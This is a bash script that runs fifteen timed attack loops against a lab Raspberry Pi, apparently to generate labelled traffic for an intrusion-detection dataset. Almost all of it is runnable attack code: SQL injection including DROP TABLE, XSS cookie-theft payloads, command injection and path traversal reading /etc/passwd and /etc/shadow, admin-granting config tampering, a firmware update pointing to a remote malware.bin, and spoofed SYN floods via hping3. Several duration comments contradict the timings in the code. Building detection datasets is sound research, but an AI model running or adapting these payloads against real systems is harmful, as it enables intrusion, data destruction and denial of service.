#!/bin/bash
# Full Web + Spoofing Attack Script
# Target: ~10k rows per attack type
# VM (192.168.1.150/170) → RPi (192.168.1.215)

TARGET="192.168.1.215"
BREAK=300  # 5min break

log() { echo "[$(date +'%H:%M:%S')] $1 - $2"; }
rest() { echo "  Resting 5min..."; sleep $BREAK; }

echo "========================================"
echo "Full Web + Spoofing Attack Script"
echo "Estimated time: ~12 hours"
echo "Start: $(date)"
echo "========================================"

# ── WEB ATTACKS ───────────────────────────

# 1. Web_SQLi (55min → ~10k rows)
echo ""; echo "=== [1/15] Web_SQLi ==="
log "Web_SQLi" "start"
END=$((SECONDS + 6600))
while [ $SECONDS -lt $END ]; do
    curl -s "http://$TARGET:5000/api/search?q=' OR 1=1--" -o /dev/null
    curl -s "http://$TARGET:5000/api/search?q=' OR 'a'='a" -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/login" -d "username=' OR '1'='1&password=x" -o /dev/null
    curl -s "http://$TARGET:5000/api/search?q=1; DROP TABLE users--" -o /dev/null
    curl -s "http://$TARGET:5000/api/search?q=' UNION SELECT 1,2,3--" -o /dev/null
    sleep 0.05
done
log "Web_SQLi" "end"
rest

# 2. Web_XSS (55min → ~10k rows)
echo ""; echo "=== [2/15] Web_XSS ==="
log "Web_XSS" "start"
END=$((SECONDS + 6600))
while [ $SECONDS -lt $END ]; do
    curl -s "http://$TARGET:5000/api/search?q=<script>alert(1)</script>" -o /dev/null
    curl -s "http://$TARGET:5000/api/search?q=<img src=x onerror=alert(1)>" -o /dev/null
    curl -s "http://$TARGET:5000/api/users?name=<svg onload=alert(1)>" -o /dev/null
    curl -s "http://$TARGET:5000/api/search?q=<body onload=alert(1)>" -o /dev/null
    curl -s "http://$TARGET:5000/api/search?q=javascript:alert(document.cookie)" -o /dev/null
    sleep 0.05
done
log "Web_XSS" "end"
rest

# 3. Web_CmdInjection (32min → ~10k rows)
echo ""; echo "=== [3/15] Web_CmdInjection ==="
log "Web_CmdInjection" "start"
END=$((SECONDS + 3840))
while [ $SECONDS -lt $END ]; do
    curl -s -X POST "http://$TARGET:5000/api/command" \
        -H "Content-Type: application/json" \
        -d '{"cmd":"ls; cat /etc/passwd"}' -o /dev/null
    curl -s "http://$TARGET:5000/api/debug?cmd=id" -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/command" \
        -H "Content-Type: application/json" \
        -d '{"cmd":"whoami && uname -a"}' -o /dev/null
    sleep 0.05
done
log "Web_CmdInjection" "end"
rest

# 4. Web_Traversal (28min → ~10k rows)
echo ""; echo "=== [4/15] Web_Traversal ==="
log "Web_Traversal" "start"
END=$((SECONDS + 3360))
while [ $SECONDS -lt $END ]; do
    curl -s "http://$TARGET:5000/api/files?path=../../etc/passwd" -o /dev/null
    curl -s "http://$TARGET:5000/api/files?path=../../../etc/shadow" -o /dev/null
    curl -s "http://$TARGET:5000/logs?file=../../etc/hosts" -o /dev/null
    curl -s "http://$TARGET:5000/backup?file=../flask_server.py" -o /dev/null
    sleep 0.05
done
log "Web_Traversal" "end"
rest

# 5. Web_FileUpload (14min → ~10k rows)
echo ""; echo "=== [5/15] Web_FileUpload ==="
log "Web_FileUpload" "start"
END=$((SECONDS + 1680))
while [ $SECONDS -lt $END ]; do
    curl -s -X POST "http://$TARGET:5000/api/upload" -F "file=@/etc/passwd" -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/upload" -F "file=@/etc/hostname" -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/upload" -F "file=@/proc/version" -o /dev/null
    sleep 0.05
done
log "Web_FileUpload" "end"
rest

# 6. Web_ConfigTamper (13min → ~10k rows)
echo ""; echo "=== [6/15] Web_ConfigTamper ==="
log "Web_ConfigTamper" "start"
END=$((SECONDS + 1560))
while [ $SECONDS -lt $END ]; do
    curl -s -X POST "http://$TARGET:5000/api/config" \
        -H "Content-Type: application/json" \
        -d '{"admin":"true","debug":"true","secret":"hacked"}' -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/config" \
        -H "Content-Type: application/json" \
        -d '{"password":"newpass","role":"admin"}' -o /dev/null
    sleep 0.05
done
log "Web_ConfigTamper" "end"
rest

# 7. Web_Firmware (13min → ~10k rows)
echo ""; echo "=== [7/15] Web_Firmware ==="
log "Web_Firmware" "start"
END=$((SECONDS + 1560))
while [ $SECONDS -lt $END ]; do
    curl -s -X POST "http://$TARGET:5000/api/firmware" \
        -H "Content-Type: application/json" \
        -d '{"version":"evil-1.0","url":"http://192.168.1.150/malware.bin"}' -o /dev/null
    curl -s "http://$TARGET:5000/api/firmware" -o /dev/null
    sleep 0.05
done
log "Web_Firmware" "end"
rest

# 8. Web_UserEnum (11min → ~10k rows)
echo ""; echo "=== [8/15] Web_UserEnum ==="
log "Web_UserEnum" "start"
END=$((SECONDS + 1320))
while [ $SECONDS -lt $END ]; do
    curl -s "http://$TARGET:5000/api/users" -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/login" -d "username=admin&password=wrong" -o /dev/null
    curl -s -X POST "http://$TARGET:5000/api/login" -d "username=root&password=wrong" -o /dev/null
    curl -s "http://$TARGET:5000/api/users?id=1" -o /dev/null
    curl -s "http://$TARGET:5000/api/users?id=2" -o /dev/null
    sleep 0.05
done
log "Web_UserEnum" "end"
rest

# ── SPOOFING ATTACKS ──────────────────────

# 9. Spoofing_HTTP (6min → ~10k rows)
echo ""; echo "=== [9/15] Spoofing_HTTP ==="
log "Spoofing_HTTP" "start"
timeout 720 hping3 --spoof 192.168.1.100 -S -i u1000 -p 80 $TARGET -q
log "Spoofing_HTTP" "end"
rest

# 10. Spoofing_Flask (6min → ~10k rows)
echo ""; echo "=== [10/15] Spoofing_Flask ==="
log "Spoofing_Flask" "start"
timeout 720 hping3 --spoof 192.168.1.100 -S -i u1000 -p 5000 $TARGET -q
log "Spoofing_Flask" "end"
rest

# 11. Spoofing_SSH (11min → ~10k rows)
echo ""; echo "=== [11/15] Spoofing_SSH ==="
log "Spoofing_SSH" "start"
timeout 1320 hping3 --spoof 192.168.1.100 -S -i u1000 -p 2244 $TARGET -q
log "Spoofing_SSH" "end"
rest

# 12. Spoofing_Telnet (11min → ~10k rows)
echo ""; echo "=== [12/15] Spoofing_Telnet ==="
log "Spoofing_Telnet" "start"
timeout 1320 hping3 --spoof 192.168.1.100 -S -i u1000 -p 23 $TARGET -q
log "Spoofing_Telnet" "end"
rest

# 13. Spoofing_FTP (13min → ~10k rows)
echo ""; echo "=== [13/15] Spoofing_FTP ==="
log "Spoofing_FTP" "start"
timeout 1560 hping3 --spoof 192.168.1.100 -S -i u1000 -p 21 $TARGET -q
log "Spoofing_FTP" "end"
rest

# 14. Spoofing_HTTP_Alt (10min → ~10k rows)
echo ""; echo "=== [14/15] Spoofing_HTTP_Alt ==="
log "Spoofing_HTTP_Alt" "start"
timeout 1200 hping3 --spoof 192.168.1.100 -S -i u1000 -p 8080 $TARGET -q
log "Spoofing_HTTP_Alt" "end"
rest

# 15. Spoofing_SSH_Custom (13min → ~10k rows)
echo ""; echo "=== [15/15] Spoofing_SSH_Custom ==="
log "Spoofing_SSH_Custom" "start"
timeout 1560 hping3 --spoof 192.168.1.101 -S -i u1000 -p 2244 $TARGET -q
log "Spoofing_SSH_Custom" "end"

echo ""
echo "========================================"
echo "All attacks complete!"
echo "End: $(date)"
echo "========================================"
